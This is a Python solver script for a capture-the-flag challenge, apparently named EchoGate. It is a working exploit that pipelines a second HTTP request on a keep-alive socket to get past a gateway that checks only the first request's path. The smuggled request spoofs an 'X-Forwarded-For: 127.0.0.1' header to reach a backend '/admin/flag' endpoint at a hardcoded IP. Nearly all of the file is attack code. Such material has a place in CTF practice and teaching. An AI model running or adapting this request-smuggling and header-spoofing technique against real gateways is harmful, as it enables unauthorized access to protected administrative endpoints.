#!/usr/bin/env python3
"""EchoGate (CTF-african) — gateway path-check bypass + X-Forwarded-For spoof.

Chain
  1. The gateway only forwards paths under `/api/` (anything else -> 403
     "path not allowed"), but it inspects only the FIRST request of a
     connection.  Subsequent requests pipelined on the same keep-alive socket
     are handed to the backend untouched.
  2. The backend's `/admin/flag` requires an "internal origin", i.e. the exact
     header `X-Forwarded-For: 127.0.0.1`.  Because the gateway never rewrites
     the smuggled request, we set it ourselves.
"""
import argparse
import re
import socket
import sys
import time

DEFAULT_HOST = "169.58.126.107"
DEFAULT_PORT = 3005


def read_response(sock, buf):
    while b"\r\n\r\n" not in buf:
        d = sock.recv(65535)
        if not d:
            raise EOFError("connection closed")
        buf += d
    head, buf = buf.split(b"\r\n\r\n", 1)
    lines = head.split(b"\r\n")
    status = lines[0].decode("latin-1")
    hdrs = {}
    for ln in lines[1:]:
        if b":" in ln:
            k, v = ln.split(b":", 1)
            hdrs[k.strip().lower()] = v.strip()
    n = int(hdrs.get(b"content-length", b"0"))
    while len(buf) < n:
        d = sock.recv(65535)
        if not d:
            raise EOFError("connection closed in body")
        buf += d
    return status, buf[:n], buf[n:]


def solve(host, port):
    s = socket.create_connection((host, port), timeout=10)
    s.settimeout(10)
    buf = b""

    # Request #1: an allowed route so the gateway opens the backend pipe.
    s.sendall(("GET /api/echo HTTP/1.1\r\nHost: %s:%d\r\n\r\n" % (host, port)).encode())
    st1, body1, buf = read_response(s, buf)
    print("[*] gateway-allowed request: %s %r" % (st1, body1))

    # Request #2: pipelined straight to the backend, bypassing the path filter.
    smuggled = (
        "GET /admin/flag HTTP/1.1\r\n"
        "Host: %s:%d\r\n"
        "X-Forwarded-For: 127.0.0.1\r\n"
        "Connection: close\r\n\r\n" % (host, port)
    ).encode()
    s.sendall(smuggled)
    st2, body2, buf = read_response(s, buf)
    print("[*] smuggled /admin/flag:   %s %r" % (st2, body2))
    s.close()

    m = re.search(rb"[A-Za-z0-9_]+\{[^}\n]+\}", body2)
    if st2.startswith("HTTP/1.1 200") and m:
        return m.group().decode()
    raise SystemExit("no flag: %s %r" % (st2, body2))


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=DEFAULT_HOST)
    ap.add_argument("--port", type=int, default=DEFAULT_PORT)
    a = ap.parse_args()
    flag = solve(a.host, a.port)
    print("[+] FLAG: %s" % flag)
